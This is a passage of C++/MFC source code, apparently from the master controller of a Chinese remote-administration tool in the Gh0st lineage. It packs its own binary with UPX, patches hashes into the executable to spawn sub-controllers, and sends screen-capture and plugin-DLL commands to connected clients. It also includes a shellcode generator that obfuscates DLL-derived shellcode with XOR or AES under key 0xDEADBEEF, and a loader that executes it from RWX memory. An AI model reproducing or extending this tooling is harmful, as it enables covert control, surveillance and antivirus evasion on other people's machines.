    std::string cmd = isCompress ? "\" --best \"" : "\" -d \"";
    std::string cmdLine = "\"" + upx + cmd + file + "\"";
    return run_cmd(cmdLine);
}

std::string ReleaseUPX()
{
    return ReleaseEXE(IDR_BINARY_UPX, "upx.exe");
}

// 解压UPX对当前应用程序进行操作
bool UPXUncompressFile(const std::string& upx, std::string &file)
{
    char path[MAX_PATH];
    DWORD len = GetModuleFileNameA(NULL, path, MAX_PATH);
    std::string curExe = path;

    if (!upx.empty()) {
        file = curExe + ".tmp";
        if (!CopyFile(curExe.c_str(), file.c_str(), FALSE)) {
            Mprintf("Failed to copy file. Error: %d\n", GetLastError());
            return false;
        }
        int result = run_upx(upx, file, false);
        // UPX 返回码: 0=成功, 1=错误, 2=警告（如文件未压缩）
        // 0 和 2 视为成功（目标是得到未压缩的文件）
        bool success = (result == 0 || result == 2);
        Mprintf("UPX decompression %s! Code: %d.\n", success ? "successful" : "failed", result);
        return success;
    }
    return false;
}

struct UpxTaskArgs {
    HWND hwnd; // 主窗口句柄
    std::string upx;
    std::string file;
    bool isCompress;
};

DWORD WINAPI UpxThreadProc(LPVOID lpParam)
{
    UpxTaskArgs* args = (UpxTaskArgs*)lpParam;
    int result = run_upx(args->upx, args->file, args->isCompress);

    // 向主线程发送完成消息，wParam可传结果
    PostMessageA(args->hwnd, WM_UPXTASKRESULT, (WPARAM)result, 0);

    DeleteFile(args->upx.c_str());
    delete args;

    return 0;
}

void run_upx_async(HWND hwnd, const std::string& upx, const std::string& file, bool isCompress)
{
    UpxTaskArgs* args = new UpxTaskArgs{ hwnd, upx, file, isCompress };
    CloseHandle(CreateThread(NULL, 0, UpxThreadProc, args, 0, NULL));
}

LRESULT CMy2015RemoteDlg::UPXProcResult(WPARAM wParam, LPARAM lParam)
{
    int exitCode = static_cast<int>(wParam);
    ShowMessage(exitCode == 0 ? _TR("操作成功"):_TR("操作失败"), _TR("UPX 处理完成"));
    return S_OK;
}

//////////////////////////////////////////////////////////////////////////

// 生成下级代理所需的哈希头文件
bool GenerateHashHeaderFile(const std::string& headerPath,
                            const std::string& pwdHash, const Validation& verify,
                            const std::string& masterHash,
                            const FeatureFlags* newFlags = nullptr)
{
    // 输入验证
    if (pwdHash.length() != 64 || masterHash.length() != 64) {
        Mprintf("错误: 哈希长度无效 (pwdHash=%d, masterHash=%d)\n",
                (int)pwdHash.length(), (int)masterHash.length());
        return false;
    }

    std::ofstream headerFile(headerPath);
    if (!headerFile.is_open()) {
        Mprintf("错误: 无法创建头文件 %s\n", headerPath.c_str());
        return false;
    }

    // 构建完整的 g_MasterID 数组 (_MAX_PATH = 260 字节)
    // 结构: [0-63] hash, [64-95] check32, [96-99] check4, [100-259] Validation
    char masterIdArr[_MAX_PATH] = {};
    WritePwdHash(masterIdArr, pwdHash, verify);

    // 构建完整的 g_UpperHash 数组 (_MAX_PATH = 260 字节)
    // 结构: [0-99] MASTER_HASH_STR + padding, [100-163] 64字节hash, [164-255] FeatureFlags
    char upperHashArr[_MAX_PATH] = { MASTER_HASH_STR };
    memcpy(upperHashArr + 100, masterHash.c_str(), 64);
    if (newFlags) {
        memcpy(upperHashArr + FEATURE_FLAGS_OFFSET, newFlags, sizeof(FeatureFlags));
    }

    // 找到最后一个非零字节的位置
    auto findLastNonZero = [](const char* arr, int size) {
        for (int i = size - 1; i >= 0; i--) {
            if (arr[i] != 0) return i + 1;
        }
        return 1;  // 至少返回1，避免空数组
    };
    int masterIdLen = findLastNonZero(masterIdArr, _MAX_PATH);
    int upperHashLen = findLastNonZero(upperHashArr, _MAX_PATH);

    // 输出字节数组的辅助函数
    auto writeByteArray = [&headerFile](const char* arr, int len) {
        for (int i = 0; i < len; i++) {
            if (i % 16 == 0) headerFile << "    ";
            headerFile << "0x" << std::hex << std::setw(2) << std::setfill('0')
                       << (unsigned int)(unsigned char)arr[i];
            if (i < len - 1) headerFile << ", ";
            if (i % 16 == 15 || i == len - 1) headerFile << "\n";
        }
        headerFile << std::dec;
    };

    headerFile << "// Auto-generated hash file for lower-level agent\n";
    headerFile << "// Generated at: " << ToPekingTimeAsString(NULL) << "\n\n";
    headerFile << "#pragma once\n\n";
    headerFile << "#include <windows.h>\n";
    headerFile << "#include \"common/hash.h\"\n\n";
    // 输出 g_MasterID 字节数组（省略尾部零）
    headerFile << "// 主控程序唯一标识\n";
    headerFile << "// 密码的哈希值\n";
    headerFile << "char g_MasterID[_MAX_PATH] = {\n";
    writeByteArray(masterIdArr, masterIdLen);
    headerFile << "};\n\n";
    // 输出 g_UpperHash 字节数组（省略尾部零）
    headerFile << "char g_UpperHash[_MAX_PATH] = {\n";
    writeByteArray(upperHashArr, upperHashLen);
    headerFile << "};\n\n";

    // 输出功能标志注释（便于下级开发商了解限制）
    if (newFlags && (newFlags->MenuFlags || newFlags->ToolbarFlags || newFlags->ContextFlags)) {
        headerFile << "// Feature flags set for this level:\n";
        headerFile << "// MenuFlags:    0x" << std::hex << std::setfill('0')
                   << std::setw(16) << newFlags->MenuFlags << "\n";
        headerFile << "// ToolbarFlags: 0x" << std::setw(16) << newFlags->ToolbarFlags << "\n";
        headerFile << "// ContextFlags: 0x" << std::setw(16) << newFlags->ContextFlags
                   << std::dec << "\n";
    }
    headerFile.close();
    Mprintf("头文件已生成: %s\n", headerPath.c_str());
    return true;
}

void CMy2015RemoteDlg::OnToolGenMaster()
{
    // 主控程序公网IP（优先使用上级FRP配置）
    std::string master;
    int port;
    GetEffectiveMasterAddress(master, port);
    if (master.empty())	{
        MessageBoxL("请通过菜单设置当前主控程序的公网地址（域名）! 此地址会写入即将生成的主控程序中。"
                    "\n只有正确设置公网地址，才能在线延长由本程序所生成的主控程序的有效期。", "提示", MB_ICONINFORMATION);
    }
    std::string masterHash(GetPwdHash());
    std::string upperHash(GetMasterHash());
    bool isSuperAdmin = (masterHash == upperHash);
    const Validation* curValidation = GetValidation();

    // 非超级管理员需要检查生成深度
    if (!isSuperAdmin && !curValidation->CanGenerate()) {
        MessageBoxL(_TR("当前主控程序没有生成下级主控的权限（MaxDepth=0）。\n请联系上级管理员获取授权。"), 
            _TR("权限不足"), MB_ICONWARNING);
        return;
    }

    if (m_superPass.empty()) {
        CInputDialog pass(this);
        pass.Init(_TR("主控生成"), _TR("当前主控程序的密码:"));
        pass.m_str = m_superPass.c_str();
        if (pass.DoModal() != IDOK || pass.m_str.IsEmpty())
            return;
        if (hashSHA256(pass.m_str.GetBuffer()) != masterHash) {
            MessageBoxL("密码不正确，无法生成主控程序!", "错误", MB_ICONWARNING);
            return;
        }
        m_superPass = pass.m_str.GetString();
    }

    // 收集生成参数：深度、密码、天数
    unsigned short newMaxDepth = 0;
    CString newPassword, newDays;

    if (isSuperAdmin) {
        // 超级管理员：3个输入框（深度、密码、天数）
        CInputDialog dlg(this);
        dlg.Init(_TR("生成主控"), _TR("可生成的最大层数:"));
        dlg.m_str = "1";
        dlg.Init2(_TR("新主控程序密码:"), "");
        dlg.Init3(_TR("使用天数:"), "365");
        if (dlg.DoModal() != IDOK)
            return;

        int inputDepth = atoi(dlg.m_str);
        if (inputDepth < 0) inputDepth = 0;
        if (inputDepth > 255) inputDepth = 255;
        newMaxDepth = (unsigned short)inputDepth;
        newPassword = dlg.m_sSecondInput;
        newDays = dlg.m_sThirdInput;
    } else {
        // 非超级管理员：深度递减，2个输入框（密码、天数）
        newMaxDepth = curValidation->MaxDepth - 1;

        CInputDialog dlg(this);
        dlg.Init(_TR("生成主控"), _TR("新主控程序密码:"));
        dlg.Init2(_TR("使用天数:"), "365");
        if (dlg.DoModal() != IDOK)
            return;

        newPassword = dlg.m_str;
        newDays = dlg.m_sSecondInput;
    }

    // 验证输入
    if (newPassword.IsEmpty()) {
        MessageBoxL(_TR("密码不能为空。"), _TR("错误"), MB_ICONWARNING);
        return;
    }
    if (newPassword.GetLength() > 15) {
        MessageBoxL(_TR("密码长度不能大于15。"), _TR("错误"), MB_ICONWARNING);
        return;
    }
    if (newDays.IsEmpty()) {
        MessageBoxL(_TR("使用天数不能为空。"), _TR("错误"), MB_ICONWARNING);
        return;
    }

    // 功能限制对话框
    CFeatureLimitsDlg limitsDlg(this);
    const FeatureFlags* inherited = GetFeatureFlags();
    if (inherited) {
        limitsDlg.SetInheritedFlags(inherited);
    }
    if (limitsDlg.DoModal() != IDOK)
        return;

    size_t size = 0;
    char path[MAX_PATH];
    DWORD len = GetModuleFileNameA(NULL, path, MAX_PATH);
    if (len == 0 || len == MAX_PATH) {
        return;
    }
    char* curEXE = ReadFileToBuffer(path, size);
    if (curEXE == nullptr) {
        MessageBoxL("读取文件失败! 请稍后再次尝试。", "错误", MB_ICONWARNING);
        return;
    }
    std::string pwdHash = hashSHA256(newPassword.GetString());
    // 使用 GetFinderString 生成更长的搜索模式，避免匹配到 .rdata 段的字符串字面量
    std::string finder = GetFinderString(masterHash.c_str());
    int iOffset = MemoryFind(curEXE, finder.c_str(), size, finder.length());
    std::string upx = ReleaseUPX();
    if (iOffset == -1) {
        SAFE_DELETE_ARRAY(curEXE);
        std::string tmp;
        if (!UPXUncompressFile(upx, tmp) || nullptr == (curEXE = ReadFileToBuffer(tmp.c_str(), size))) {
            MessageBoxL("操作文件失败! 请稍后再次尝试。", "错误", MB_ICONWARNING);
            if (!upx.empty()) DeleteFile(upx.c_str());
            if (!tmp.empty()) DeleteFile(tmp.c_str());
            return;
        }
        DeleteFile(tmp.c_str());
        iOffset = MemoryFind(curEXE, finder.c_str(), size, finder.length());
        if (iOffset == -1) {
            SAFE_DELETE_ARRAY(curEXE);
            MessageBoxL("操作文件失败! 请稍后再次尝试。", "错误", MB_ICONWARNING);
            return;
        }
    }
    std::string id = genHMAC(pwdHash, m_superPass);
    Validation verify(atof(newDays), master.c_str(), port<=0 ? 6543 : port, id.c_str(), newMaxDepth);
    if (!WritePwdHash(curEXE + iOffset, pwdHash, verify)) {
        MessageBoxL("写入哈希失败! 无法生成主控。", "错误", MB_ICONWARNING);
        SAFE_DELETE_ARRAY(curEXE);
        return;
    }
    // 准备功能标志（在块外定义，便于后续传递给头文件生成函数）
    FeatureFlags featureFlags = {};
    memcpy(featureFlags.Version, FEATURE_FLAGS_VERSION, 4);
    featureFlags.MenuFlags = limitsDlg.GetMenuFlags();
    featureFlags.ToolbarFlags = limitsDlg.GetToolbarFlags();
    featureFlags.ContextFlags = limitsDlg.GetContextFlags();

    char str[100] = {}, markArr[] = { MASTER_HASH_STR };
    memcpy(str, markArr, sizeof(markArr));
    if (-1 != (iOffset = MemoryFind(curEXE, str, size, sizeof(str)))) {
		memcpy(curEXE + iOffset + 100, masterHash.c_str(), 64);
		curEXE[iOffset + 100 + 64] = '\0';  // 确保 null 终止

		// 写入功能标志到 g_UpperHash[164-255]
		memcpy(curEXE + iOffset + FEATURE_FLAGS_OFFSET, &featureFlags, sizeof(featureFlags));
    }
    else {
		Mprintf("警告: 在主控程序中未找到 MASTER_HASH_STR 标记，无法写入主控哈希。\n");
    }
    CComPtr<IShellFolder> spDesktop;
    HRESULT hr = SHGetDesktopFolder(&spDesktop);
    if (FAILED(hr)) {
        MessageBoxL("Explorer 未正确初始化! 请稍后再试。", "提示", MB_ICONINFORMATION);
        SAFE_DELETE_ARRAY(curEXE);
        return;
    }
    // 过滤器：显示所有文件和特定类型文件（例如文本文件）
    CFileDialog fileDlg(FALSE, _T("exe"), BRAND_EXE_NAME, OFN_HIDEREADONLY | OFN_OVERWRITEPROMPT,
                        _T("EXE Files (*.exe)|*.exe|All Files (*.*)|*.*||"), AfxGetMainWnd());
    int ret = 0;
    try {
        ret = fileDlg.DoModal();
    } catch (...) {
        MessageBoxL("文件对话框未成功打开! 请稍后再试。", "提示", MB_ICONINFORMATION);
        SAFE_DELETE_ARRAY(curEXE);
        return;
    }
    if (ret == IDOK) {
        CString name = fileDlg.GetPathName();
        CFile File;
        BOOL r = File.Open(name, CFile::typeBinary | CFile::modeCreate | CFile::modeWrite);
        if (!r) {
            MessageBoxL(_TR("主控程序创建失败!") + "\r\n" + name, "提示", MB_ICONWARNING);
            SAFE_DELETE_ARRAY(curEXE);
            return;
        }
        File.Write(curEXE, size);
        File.Close();

        // 生成头文件，包含下级代理所需的哈希信息（固定文件名，下级只需替换此文件）
        std::string headerPath = std::string(name.GetString());
        size_t slashPos = headerPath.find_last_of("\\/");
        if (slashPos != std::string::npos) {
            headerPath = headerPath.substr(0, slashPos + 1) + "generated_hash.h";
        } else {
            headerPath = "generated_hash.h";
        }
        GenerateHashHeaderFile(headerPath, pwdHash, verify, masterHash, &featureFlags);

        CString depthInfo;
        depthInfo.Format(_TR("\r\n生成深度: %d (可继续生成%d层下级)"), newMaxDepth, newMaxDepth);
        if (!upx.empty()) {
#ifndef _DEBUG // DEBUG 模式用UPX压缩的程序可能无法正常运行
            run_upx_async(GetSafeHwnd(), upx, name.GetString(), true);
            MessageBoxL(_TR("正在UPX压缩，请关注信息提示。") + "\r\n" + _TR("文件位于: ") + name + depthInfo, "提示", MB_ICONINFORMATION);
#endif
        } else
            MessageBoxL(_TR("生成成功! 文件位于:") + "\r\n" + name + depthInfo, "提示", MB_ICONINFORMATION);
    }
	Mprintf("主控程序生成: PwdHash= %s HMAC= %s MaxDepth= %d. UpperHash: %s.\n", pwdHash.c_str(), id.c_str(), newMaxDepth, masterHash.c_str());
    SAFE_DELETE_ARRAY(curEXE);
}


void CMy2015RemoteDlg::OnHelpImportant()
{
    const char* msg =
        "本软件以“现状”提供，不附带任何保证。使用本软件的风险由用户自行承担。"
        "我们不对任何因使用本软件而引发的非法或恶意用途负责。用户应遵守相关法律"
        "法规，并负责任地使用本软件。开发者对任何因使用本软件产生的损害不承担责任。";
    MessageBoxL(_L(msg), "免责声明", MB_ICONINFORMATION);
}


void CMy2015RemoteDlg::OnHelpFeedback()
{
    CString content = THIS_CFG.GetStr("settings", "FeedbackUrl", BRAND_URL_FEEDBACK).c_str();
    if (content.Left(4).CompareNoCase(_T("http")) == 0) {
        ShellExecute(NULL, _T("open"), content, NULL, NULL, SW_SHOWNORMAL);
    } else {
        MessageBoxL(content, _TR("反馈"), MB_ICONINFORMATION);
    }
}

void CMy2015RemoteDlg::OnDynamicSubMenu(UINT nID)
{
    if (m_DllList.size() == 0) {
        MessageBoxL(_L("请将64位的DLL放于主控程序的 'Plugins' 目录，再来点击此项菜单。")+
                    _L("\n执行未经测试的代码可能造成程序崩溃。"), "提示", MB_ICONINFORMATION);
        char path[_MAX_PATH];
        GetModuleFileNameA(NULL, path, _MAX_PATH);
        GET_FILEPATH(path, "Plugins");
        m_DllList = ReadAllDllFilesWindows(path);
        return;
    }
    int menuIndex = nID - ID_DYNAMIC_MENU_BASE;  // 计算菜单项的索引（基于 ID）
    EnterCriticalSection(&m_cs);
    POSITION Pos = m_CList_Online.GetFirstSelectedItemPosition();
    while (Pos && menuIndex < m_DllList.size()) {
        Buffer* buf = m_DllList[menuIndex]->Data;
        int	iItem = m_CList_Online.GetNextSelectedItem(Pos);
        context* ContextObject = GetContextByListIndex(iItem);
        if (!ContextObject) continue;
        ContextObject->Send2Client( buf->Buf(), 1 + sizeof(DllExecuteInfo) );
    }
    LeaveCriticalSection(&m_cs);
}
void CMy2015RemoteDlg::OnOnlineVirtualDesktop()
{
    BYTE	bToken[32] = { COMMAND_SCREEN_SPY, 2, ALGORITHM_DIFF, THIS_CFG.GetInt("settings", "MultiScreen", TRUE) };
    SendSelectedCommand(bToken, sizeof(bToken));
}


void CMy2015RemoteDlg::OnOnlineGrayDesktop()
{
    if (!ShouldRemoteControl())
        return;
    BYTE	bToken[32] = { COMMAND_SCREEN_SPY, 0, ALGORITHM_GRAY, THIS_CFG.GetInt("settings", "MultiScreen", TRUE) };
    SendSelectedCommand(bToken, sizeof(bToken));
}


void CMy2015RemoteDlg::OnOnlineRemoteDesktop()
{
    if (!ShouldRemoteControl())
        return;
    BYTE	bToken[32] = { COMMAND_SCREEN_SPY, 1, ALGORITHM_DIFF, THIS_CFG.GetInt("settings", "MultiScreen", TRUE) };
    SendSelectedCommand(bToken, sizeof(bToken));
}


void CMy2015RemoteDlg::OnOnlineH264Desktop()
{
    if (!ShouldRemoteControl())
        return;
    BYTE	bToken[32] = { COMMAND_SCREEN_SPY, 0, ALGORITHM_H264, THIS_CFG.GetInt("settings", "MultiScreen", TRUE) };
    SendSelectedCommand(bToken, sizeof(bToken));
}


void CMy2015RemoteDlg::OnWhatIsThis()
{
    CString content = THIS_CFG.GetStr("settings", "HelpUrl", BRAND_URL_WIKI).c_str();
    if (content.Left(4).CompareNoCase(_T("http")) == 0) {
        ShellExecute(NULL, _T("open"), content, NULL, NULL, SW_SHOWNORMAL);
    } else {
        MessageBoxL(content, _TR("帮助"), MB_ICONINFORMATION);
    }
}


void CMy2015RemoteDlg::OnOnlineAuthorize()
{
    // 检查选中的客户端是否已在授权数据库中
    std::string ip, machineName, sn;
    EnterCriticalSection(&m_cs);
    int nItem = m_CList_Online.GetNextItem(-1, LVNI_SELECTED);
    context* ctx = GetContextByListIndex(nItem);
    if (ctx) {
        ip = ctx->GetClientData(ONLINELIST_IP).GetString();
        machineName = ctx->GetClientData(ONLINELIST_COMPUTER_NAME).GetString();
    }
    LeaveCriticalSection(&m_cs);

    if (m_superPass.empty()) {
        CInputDialog pass(this);
        pass.Init(_TR("需要密码"), _TR("当前主控程序的密码:"));
        if (pass.DoModal() != IDOK || pass.m_str.IsEmpty())
            return;
        std::string masterHash(GetPwdHash());
        if (hashSHA256(pass.m_str.GetBuffer()) != masterHash) {
            MessageBoxL("密码不正确!", "错误", MB_ICONWARNING);
            return;
        }
        m_superPass = pass.m_str;
    }

    CInputDialog dlg(this);
    dlg.Init(_TR("发送授权"), _TR("授权天数:"));
    dlg.Init2(_TR("并发连接数:"), std::to_string(100).c_str());
    if (dlg.DoModal() != IDOK || atoi(dlg.m_str) <= 0)
        return;
    BYTE	bToken[32] = { CMD_AUTHORIZATION };
    unsigned short days = atoi(dlg.m_str);
    unsigned short num = atoi(dlg.m_sSecondInput);
    uint32_t tm = clock();
    // 2字节天数+2字节主机数+4字节时间戳+消息签名
    memcpy(bToken+1, &days, sizeof(days));
    memcpy(bToken+3, &num, sizeof(num));
    memcpy(bToken + 8, &tm, sizeof(tm));
    uint64_t signature = SignMessage(m_superPass, bToken, 12);
    memcpy(bToken + 12, &signature, sizeof(signature));
    SendSelectedCommand(bToken, sizeof(bToken));
}

CString FormatValue(double dValue, LPCTSTR szUnit)
{
    CString str;
    if (dValue == (int)dValue)
        str.FormatL(_T("%d%s"), (int)dValue, szUnit);
    else
        str.FormatL(_T("%.1f%s"), dValue, szUnit);
    return str;
}

CString GetElapsedTime(LPCTSTR szBaseTime)
{
    int nYear, nMonth, nDay, nHour, nMin, nSec;
    if (_stscanf_s(szBaseTime, _T("%d-%d-%d %d:%d:%d"),
                   &nYear, &nMonth, &nDay, &nHour, &nMin, &nSec) != 6) {
        return _T("0s");
    }

    CTime tmBase(nYear, nMonth, nDay, nHour, nMin, nSec);
    CTime tmNow = CTime::GetCurrentTime();
    __int64 nSeconds = (tmNow - tmBase).GetTotalSeconds();
    if (nSeconds < 0) nSeconds = -nSeconds;

    if (nSeconds < 60)
        return FormatValue((double)nSeconds, _T("s"));
    else if (nSeconds < 3600)
        return FormatValue(nSeconds / 60.0, _T("m"));
    else if (nSeconds < 86400)
        return FormatValue(nSeconds / 3600.0, _T("h"));
    else
        return FormatValue(nSeconds / 86400.0, _T("d"));
}

void CMy2015RemoteDlg::OnListClick(NMHDR* pNMHDR, LRESULT* pResult)
{
    LPNMITEMACTIVATE pNMItem = (LPNMITEMACTIVATE)pNMHDR;
    int iItem = pNMItem->iItem;

    CLock lock(m_cs);
    context* ctx = GetContextByListIndex(iItem);
    if (ctx) {
        // 获取数据
        CString res[RES_MAX];
        CString startTime = ctx->GetClientData(ONLINELIST_STARTTIME);
        ctx->GetAdditionalData(res);
        FlagType type = ctx->GetFlagType();
        static std::map<FlagType, std::string> typMap = {
            {FLAG_WINOS, "WinOS"}, {FLAG_UNKNOWN, "Unknown"}, {FLAG_SHINE, "Shine"},
            {FLAG_FUCK, "FUCK"}, {FLAG_HELLO, "Hello"}, {FLAG_HELL, "HELL"},
        };
        CString processInfo;
        if (!res[RES_PID].IsEmpty() || !res[RES_FILESIZE].IsEmpty()) {
            processInfo.FormatL("\r\n进程 PID: %s %s", res[RES_PID].IsEmpty() ? "" : res[RES_PID], res[RES_FILESIZE].IsEmpty() ? "" : res[RES_FILESIZE]);
        }
        // 拼接内容
        CString strText;
        std::string expired = res[RES_EXPIRED_DATE];
        expired = expired.empty() ? "" : " Expired on " + expired;
        strText.FormatL(_T("文件路径: %s%s %s%s\r\n系统信息: %s 位 %s 核心 %s GB %s\r\n启动信息: %s %s %s%s %s\r\n上线信息: %s %d %s Master-%s\r\n客户信息: %s"),
                        res[RES_PROGRAM_BITS].IsEmpty() ? "" : res[RES_PROGRAM_BITS] + _L(" 位 "), res[RES_FILE_PATH], res[RES_EXE_VERSION], processInfo,
                        res[RES_SYSTEM_BITS], res[RES_SYSTEM_CPU], res[RES_SYSTEM_MEM], res[RES_RESOLUTION], startTime, expired.c_str(),
                        res[RES_USERNAME], res[RES_ISADMIN] == "1" ? _L("[管理员]") : res[RES_ISADMIN].IsEmpty() ? "" : _L("[非管理员]"), GetElapsedTime(startTime),
                        ctx->GetProtocol().c_str(), ctx->GetServerPort(), typMap[type].c_str(), ctx->GetMasterID().c_str(), res[RES_CLIENT_ID]);
        std::string geo = res[RES_CLIENT_PUBIP].IsEmpty() ? "" : m_IPConverter->GetGeoLocation(res[RES_CLIENT_PUBIP].GetString());
        if (m_HasLocDB) {
            CString qqwryLoc;
            qqwryLoc.FormatL("\r\n地理信息: %s", geo.c_str());
            strText += qqwryLoc;
        }

        // 获取鼠标位置
        CPoint pt;
        GetCursorPos(&pt);

        // 清理旧提示
        DeletePopupWindow(TRUE);

        // 创建提示窗口
        m_pFloatingTip = new CWnd();
        int width = res[RES_FILE_PATH].GetLength() * 10 + 36;
        width = min(max(width, 360), 800);
        CRect rect(pt.x, pt.y, pt.x + width, pt.y + 120); // 宽度、高度

        BOOL bOk = m_pFloatingTip->CreateEx(
                       WS_EX_TOPMOST | WS_EX_TOOLWINDOW | WS_EX_NOACTIVATE,
                       _T("STATIC"),
                       strText,
                       WS_POPUP | WS_VISIBLE | WS_BORDER | SS_LEFT | SS_NOTIFY,
                       rect,
                       this,
                       0);

        if (bOk) {
            m_pFloatingTip->SetFont(GetFont());
            m_pFloatingTip->ShowWindow(SW_SHOW);
            SetTimer(TIMER_CLOSEWND, 5000, nullptr);
        } else {
            SAFE_DELETE(m_pFloatingTip);
        }
    }

    *pResult = 0;
}


void CMy2015RemoteDlg::OnOnlineUnauthorize()
{
    // 检查选中的客户端是否已在授权数据库中
    std::string ip, machineName, sn;
    EnterCriticalSection(&m_cs);
    int nItem = m_CList_Online.GetNextItem(-1, LVNI_SELECTED);
    context* ctx = GetContextByListIndex(nItem);
    if (ctx) {
        ip = ctx->GetClientData(ONLINELIST_IP).GetString();
        machineName = ctx->GetClientData(ONLINELIST_COMPUTER_NAME).GetString();
    }
    LeaveCriticalSection(&m_cs);

    if (m_superPass.empty()) {
        CInputDialog pass(this);
        pass.Init(_TR("需要密码"), _TR("当前主控程序的密码:"));
        if (pass.DoModal() != IDOK || pass.m_str.IsEmpty())
            return;
        std::string masterHash(GetPwdHash());
        if (hashSHA256(pass.m_str.GetBuffer()) != masterHash) {
            MessageBoxL("密码不正确!", "错误", MB_ICONWARNING);
            return;
        }
        m_superPass = pass.m_str;
    }

    BYTE	bToken[32] = { CMD_AUTHORIZATION };
    unsigned short days = 0;
    unsigned short num = 1;
    uint32_t tm = clock();
    // 2字节天数+2字节主机数+4字节时间戳+消息签名
    memcpy(bToken + 1, &days, sizeof(days));
    memcpy(bToken + 3, &num, sizeof(num));
    memcpy(bToken + 8, &tm, sizeof(tm));
    uint64_t signature = SignMessage(m_superPass, bToken, 12);
    memcpy(bToken + 12, &signature, sizeof(signature));
    SendSelectedCommand(bToken, sizeof(bToken));
}


void CMy2015RemoteDlg::OnToolRequestAuth()
{
    std::string pwd = THIS_CFG.GetStr("settings", "Password");
    BOOL noPwd = pwd.empty();
    if (noPwd && IDYES != MessageBoxL("本软件仅限于合法、正当、合规的用途。\r\n您是否同意？",
                                      "声明", MB_ICONQUESTION | MB_YESNO))
        return;
    CInputDialog dlg(this);
    dlg.m_str = getDeviceID(GetHardwareID()).c_str();
    dlg.Init(noPwd ? _TR("请求授权") : _TR("序列号"), _TR("序列号(唯一ID):"));
    if (!noPwd)
        dlg.Init2(_TR("授权口令:"), pwd.c_str());
    if (IDOK == dlg.DoModal() && noPwd) {
        CString content = THIS_CFG.GetStr("settings", "RequestAuthUrl", BRAND_URL_REQUEST_AUTH).c_str();
        if (content.Left(4).CompareNoCase(_T("http")) == 0) {
            ShellExecute(NULL, _T("open"), content, NULL, NULL, SW_SHOWNORMAL);
        } else {
            MessageBoxL(content, _TR("请求授权"), MB_ICONINFORMATION);
        }
    }
}


void CMy2015RemoteDlg::OnToolInputPassword()
{
    if (CheckValid(-1)) {
        CString pwd = THIS_CFG.GetStr("settings", "Password", "").c_str();
        auto v = splitString(pwd.GetBuffer(), '-');
        CString info;
        info.FormatL("软件有效期限: %s ~ %s, 并发连接数量: %d.", v[0].c_str(), v[1].c_str(), atoi(v[2].c_str()));
        if (IDYES == MessageBoxL(info + _TR("\n如需修改授权信息，请联系管理员。是否现在修改授权？"), "提示", MB_YESNO | MB_ICONINFORMATION)) {
            CPasswordDlg dlg(this);
            std::string hardwareID = GetHardwareID();
            std::string hashedID = hashSHA256(hardwareID);
            std::string deviceID = getFixedLengthID(hashedID);
            dlg.m_sDeviceID = deviceID.c_str();
            dlg.m_sPassword = THIS_CFG.GetStr("settings", "Password", "").c_str();
            dlg.m_sPasscodeHmac = THIS_CFG.GetStr("settings", "PwdHmac", "").c_str();
            if (IDOK == dlg.DoModal() && !dlg.m_sPassword.IsEmpty()) {
                THIS_CFG.SetStr("settings", "SN", dlg.m_sDeviceID.GetString());
                THIS_CFG.SetStr("settings", "Password", dlg.m_sPassword.GetString());
                THIS_CFG.SetStr("settings", "PwdHmac", dlg.m_sPasscodeHmac.GetString());
#ifdef _DEBUG
                SetTimer(TIMER_CHECK, 10 * 1000, NULL);
#else
                SetTimer(TIMER_CHECK, 600 * 1000, NULL);
#endif
            }
        }
    }
}

bool safe_exec(void *exec)
{
    __try {
        ((void(*)())exec)();
        return true;
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        VirtualFree(exec, 0, MEM_RELEASE);
    }
    return false;
}

/* Example: <Select TinyRun.dll to build "tinyrun.c">
#include "tinyrun.c"
#include <windows.h>
#include <stdio.h>

int main() {
	void* exec = VirtualAlloc(NULL,Shellcode_len,MEM_COMMIT | MEM_RESERVE,PAGE_EXECUTE_READWRITE);
	if (exec) {
		memcpy(exec, Shellcode, Shellcode_len);
		((void(*)())exec)();
		Sleep(INFINITE);
	}
	return 0;
}
*/
#include "common/obfs.h"
void shellcode_process(ObfsBase *obfs, bool load = false, const char* suffix = ".c")
{
    CFileDialog fileDlg(TRUE, NULL, NULL, OFN_HIDEREADONLY | OFN_OVERWRITEPROMPT,
        load ? _T("BIN Files (*.bin)|*.bin|All Files (*.*)|*.*||"):
        _T("DLL Files (*.dll)|*.dll|All Files (*.*)|*.*||"), AfxGetMainWnd());
    int ret = 0;
    try {
        ret = fileDlg.DoModal();
    } catch (...) {
        AfxMessageBoxL("文件对话框未成功打开! 请稍后再试。", MB_ICONWARNING);
        return;
    }
    if (ret == IDOK) {
        CString name = fileDlg.GetPathName();
        CFile File;
        BOOL r = File.Open(name, CFile::typeBinary | CFile::modeRead);
        if (!r) {
            AfxMessageBoxL(_TR("文件打开失败! 请稍后再试。") + "\r\n" + name, MB_ICONWARNING);
            return;
        }
        int dwFileSize = File.GetLength();
        int padding = ALIGN16(dwFileSize) - dwFileSize;
        LPBYTE szBuffer = new BYTE[dwFileSize + padding];
        memset(szBuffer + dwFileSize, 0, padding);
        File.Read(szBuffer, dwFileSize);
        File.Close();

        LPBYTE srcData = NULL;
        int srcLen = 0;
        if (load) {
            const uint32_t key = 0xDEADBEEF;
            obfs->DeobfuscateBuffer(szBuffer, dwFileSize, key);
            void* exec = VirtualAlloc(NULL, dwFileSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
            if (exec) {
                memcpy(exec, szBuffer, dwFileSize);
                if (safe_exec(exec)) {
                    AfxMessageBoxL("Shellcode 执行成功! ", MB_ICONINFORMATION);
                } else {
                    AfxMessageBoxL("Shellcode 执行失败! 请用本程序生成的 bin 文件进行测试! ", MB_ICONERROR);
                }
            }
        } else if (MakeShellcode(srcData, srcLen, (LPBYTE)szBuffer, dwFileSize, true)) {
            TCHAR buffer[MAX_PATH];
            _tcscpy_s(buffer, name);
            PathRemoveExtension(buffer);
            const uint32_t key = 0xDEADBEEF;
            obfs->ObfuscateBuffer(srcData, srcLen, key);
            if (obfs->WriteFile(CString(buffer) + suffix, srcData, srcLen, "Shellcode")) {
                AfxMessageBoxL(_TR("Shellcode 生成成功! 请自行编写调用程序。") + "\r\n" + CString(buffer) + suffix,
                               MB_ICONINFORMATION);
            }
        }
        SAFE_DELETE_ARRAY(srcData);
        SAFE_DELETE_ARRAY(szBuffer);
    }
}

void CMy2015RemoteDlg::OnToolGenShellcode()
{
    ObfsBase obfs;
    shellcode_process(&obfs);
}

void CMy2015RemoteDlg::OnObfsShellcode()
{
    Obfs obfs;
    shellcode_process(&obfs);
}

void CMy2015RemoteDlg::OnShellcodeAesCArray()
{
    ObfsAes obfs;
    shellcode_process(&obfs);
}


